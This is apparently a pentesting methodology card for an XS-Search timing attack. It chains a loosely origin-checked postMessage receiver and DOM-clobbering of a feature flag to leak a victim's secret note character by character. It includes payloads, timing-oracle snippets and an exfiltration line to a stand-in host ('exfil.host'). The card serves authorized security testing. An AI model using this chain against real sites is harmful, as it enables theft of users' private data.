# performance.now XS-Search Timing Oracle (DOM-clobber + postMessage)

`pentesting-web/xs-search/performance.now-example.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/performance.now-example.md)

> A same-site postMessage XS-Search oracle that leaks a secret (e.g. a flag/note) character-by-character by timing how long a victim page's search() branch blocks the shared event loop, after DOM-clobbering a feature flag to force the expensive code path.

## Fire when you see (fingerprints)
- postMessage handler that writes attacker HTML into innerHTML via a 'preview'/'search' op
- origin check using e.origin.endsWith("somedomain") rather than an exact-origin comparison
- handler does not validate e.source or individual message fields
- a client-side search/highlight feature gated by a global flag (e.g. window.enable_experimental_features) that can be DOM-clobbered
- same-site subdomain the attacker controls (co-location in same renderer process)
- search routine that appends <mark> highlights / re-renders results per match


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* in the app's JS locate a `message` receiver that (a) writes a message field into `innerHTML` via a `preview`/`search` op, (b) gates an expensive client-side search/highlight behind a global flag, and (c) checks origin with `e.origin.endsWith(...)` rather than an exact compare · *expect:* all three present in one handler (and `e.source` unchecked) · *→* pass: P1 · fail: no clobberable-flag + innerHTML + loose-origin receiver, stop.
- [P0.2] attacker page on a same-site origin/subdomain you control (co-located renderer) + victim = your own account B holding a known test note/flag; proxy on; baseline the preview and search messages.

**P1 · Surface mapping**
- [P1.1] All `message` receivers in the app (grep `addEventListener('message'` / `onmessage`), note each op set.
- [P1.2] Which receivers sink a field into `innerHTML` (preview/search/render ops).
- [P1.3] Global feature flags gating an expensive search/highlight path that are DOM-clobberable via named-element shadowing.
- [P1.4] Same-site subdomains/origins you can host the attacker page on, and whether the origin check is `endsWith`-style.

**P2 · Detection probes**
- [P2.1] *trigger:* loose-origin receiver · *do:* host the attacker page on an origin whose serialized origin ends with the trusted suffix; send the `preview` message · *expect:* handler accepts (no exact-origin reject; `e.source` not validated) · *→* pass: P2.2 · fail: exact-origin enforced, class blocked.
- [P2.2] *do:* send ONLY the `preview` payload that clobbers the flag (`<img name="enable_experimental_features">`, see Payloads), then check the named element survived sanitization and the global now resolves to it · *expect:* `search()` stops early-returning (expensive branch reachable) · *→* pass: P2.3 · fail: sanitizer strips the named element / flag not clobberable, stop.
- [P2.3] *do:* calibrate the busy-loop oracle — `postMessage{op:search}` then `await sleep(1)` and read the `performance.now()` delta (see Payloads), known-hit prefix vs known-miss random, median of several; optionally the `longtask` variant after `supportedEntryTypes.includes('longtask')` and filtering by `startTime` · *expect:* hit delta > ~200ms, miss low, separable · *→* pass: P3 · fail: distributions overlap → fixed threshold unusable on this bot, pivot P5.

**P3 · Confirmation**
- [P3.1] *do:* deterministic one-variable test — `flag+correct_char` vs `flag+wrong_char`, median of ≥3, recreate the iframe per guess to reset appended `<mark>` DOM · *expect:* correct ≥ threshold, wrong < threshold, reproducible · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* recover ONE unknown next char of account B's note via the extraction loop (reference the exploit in Payloads); return a distinct `timeout` value (not `true`) on the `Promise.race` so an unrelated stall isn't a false hit · *expect:* exactly one char passes and matches ground truth · floor: message-only oracle (no server request per guess) — do NOT cache-bust; your own note; stop at one-char proof.
- [P4.2] *do:* if the raw-delta signal is noisy on a headless bot, switch to the `longtask` oracle — drain `takeRecords()` and filter `startTime >= started` (see Payloads) · *expect:* a `>=50ms` entry on the hit branch only · *→* keep whichever classifier is cleaner.

**P5 · Escalation & chaining**
- [P5.1] *do:* extract enough of account B's note char-by-char to prove reliable full recovery; exfil the growing prefix to your own listener (`new Image().src=...`) · *expect:* contiguous prefix growth · ceiling = disclosure of that note/secret.
- [P5.2] chains: the enabling primitive is **dom-clobbering.md** and the receiver bug is **postmessage-vulnerabilities** (Related) — report the clobber + loose-origin receiver on their own merits; pivot to **performance.now-+-force-heavy-task.md** (cross-origin embed variant) if Site-Isolation moves the frame to another renderer and empties the loop/observer. Note the cross-site variant loses victim cookies to `SameSite=Lax/Strict` → needs the same-site foothold or a top-nav/popup variant.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: the receiver source (origin check + innerHTML sink + flag gate), the origin-bypass proof, the clobber-survives-sanitizer proof, hit/miss timing distributions + threshold, the per-char console log with ground truth, and the exfil request. Run the 8-gate. Severity = demonstrated ceiling (what the leaked note/secret is); confirm the false-hit caveat (race timeout) was controlled.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control (exact-origin check, sanitizer strips named elements, Site-Isolation process split, SameSite cookie loss, overlapping distributions) + evidence ref to this card's `## Live results` and engagement memory. Refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a stable 1-bit event-loop timing oracle on a same-site foothold, replayed clean against your OWN account B's note — after DOM-clobbering the gated feature flag (`<img name="enable_experimental_features">` via the `preview` op) so the expensive `search()` branch is reachable, `postMessage{op:search, payload: flag+candidate}` then `await sleep(1)` and read the `performance.now()` delta: a correct guess keeps the shared event loop busy (`delta > ~200ms`) far longer than a miss. Confirmed when `flag+correct_char` ≥ threshold and `flag+wrong_char` < threshold over a median of ≥3 (recreate the iframe per guess to reset appended `<mark>` DOM), the char matching ground truth. The loose-origin accept (`e.origin.endsWith(...)`, `e.source` unchecked) and clobber-survives-sanitizer are prerequisite proofs.
- **Success shapes:** raw-delta oracle (`performance.now()-t1 > 200`) primary; `PerformanceObserver` `longtask` variant (drain `takeRecords()`, keep `startTime >= started ∧ duration >= 50ms`) after `supportedEntryTypes.includes('longtask')`, used when the delta is noisy on a headless bot; the DOM-clobber enabler (named-element shadowing a global the sanitizer kept) and the `endsWith` origin bypass are the enabling shapes. An empty longtask observer when the frame ran in another process (Site-Isolation) is not a negative — measure placement.
- **Benign proof (floor):** victim = your OWN account B's known test note on a same-site origin you control; recover ONE unknown next char then stop (no real-data dump); message-only oracle — no server request per guess, so do NOT cache-bust; return a distinct `timeout` value (not `true`) on the `Promise.race` so an unrelated stall is not a false hit.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: demonstrated ceiling = whatever the leaked note/secret is (session/CSRF/PII → higher; low-value field → Low) — the value actually recovered, not the theoretical max. Precondition = a same-site foothold co-locating the renderer + a loose-origin innerHTML receiver + a DOM-clobberable feature flag (the cross-site variant loses victim cookies to `SameSite=Lax/Strict`).
- **Fallback:** clean deterministic oracle (median hit delta ≥ threshold ∧ miss < threshold, or the filtered `longtask ≥ 50ms` on the hit branch only), extraction checked against your own ground-truth note, with the race-timeout false-hit guard confirmed in place.

**Dedup:** per-input · key = {same-site receiver route-template × the clobbered feature-flag gating the expensive branch} — the DOM-clobber primitive and the loose-origin postMessage receiver are each also reported on their own merits (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Send only the 'preview' message first, then confirm the named <img> survives sanitization and that a later 'search' reaches the expensive branch
- Calibrate with a known-hit prefix vs a known-miss random value; a true hit should block the loop far longer (threshold e.g. >200ms)
- If hit/miss distributions overlap, the fixed threshold is not usable on that browser/bot
- Check PerformanceObserver.supportedEntryTypes.includes("longtask") before using the long-task variant
- Measure actual frame/process placement (Site Isolation may move cross-site frames to another renderer, emptying the observer)


## Exploitation
- Attacker page embeds an iframe to the victim same-site origin
- Per candidate char: postMessage {op:preview, payload:'<img name="enable_experimental_features">'} to DOM-clobber the feature global so search() stops returning early
- postMessage {op:search, payload: flag+candidate}, then await sleep(1) and read performance.now() delta
- Large delay => victim took the expensive (matching) branch => candidate correct; append and continue
- Exfiltrate recovered prefix via new Image().src='//exfil.host/log?'+prefix


## Escalation
- Extract full secret/flag by iterating the alphabet per position in a loop
- Pivot to heavier-positive-branch forcing when signal is noisy on headless bots


## Bypasses
- e.origin.endsWith() substring check bypassed by an attacker origin whose serialized origin ends with the trusted suffix
- DOM-clobbering survives an HTML sanitizer that keeps harmless named elements, shadowing an expected global


## Payloads
```
<img name="enable_experimental_features">
w.postMessage({op:'search', payload: flag}, '*')
return performance.now() - t1 > 200
entries.some(e => e.startTime >= started && e.duration >= 50)
```


## Tools
- performance.now()
- PerformanceObserver (type:longtask, buffered:true)
- Promise.race timeout fallback (should return a distinct 'timeout' value, not true, to avoid false hits)


## Notes
- Message-only oracle: no request per guess, so do NOT cache-bust; each guess runs search() against note already in memory
- Reset accumulated DOM between probes (recreate iframe per guess) when highlights are appended but never cleared
- Classify using median/average of several probes, not a single run
- Long-task observer only sees tasks in its own top-level page, not popups/other-process frames
- Cross-site version often loses victim cookies to SameSite=Lax/Strict; needs same-site foothold or top-level nav/popup variant


## Related
- pentesting-web/xss-cross-site-scripting/dom-clobbering.md
- performance.now-+-force-heavy-task.md
- event-loop-blocking-+-lazy-images.md
- XS-Leaks Wiki Execution Timing
- pentesting-web/postmessage-vulnerabilities
